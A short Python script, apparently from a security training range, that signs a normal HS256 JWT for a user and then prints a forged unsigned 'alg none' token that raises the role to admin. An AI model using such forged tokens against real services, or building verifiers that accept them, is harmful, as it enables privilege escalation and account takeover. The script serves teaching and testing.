import base64,hashlib,hmac,json,time
def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")
sec=b"range-demo-secret-do-not-reuse"
def mk(payload):
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
    p=b64u(json.dumps(payload,separators=(",",":")).encode())
    s=b64u(hmac.new(sec,f"{h}.{p}".encode(),hashlib.sha256).digest())
    return f"{h}.{p}.{s}"
print(mk({"sub":"alice","role":"user","tenant":"t1","exp":int(time.time())+3600}))
print(b64u(json.dumps({"alg":"none","typ":"JWT"},separators=(",",":")).encode())+"."+b64u(json.dumps({"sub":"alice","role":"admin","tenant":"t1","exp":int(time.time())+3600},separators=(",",":")).encode())+".")
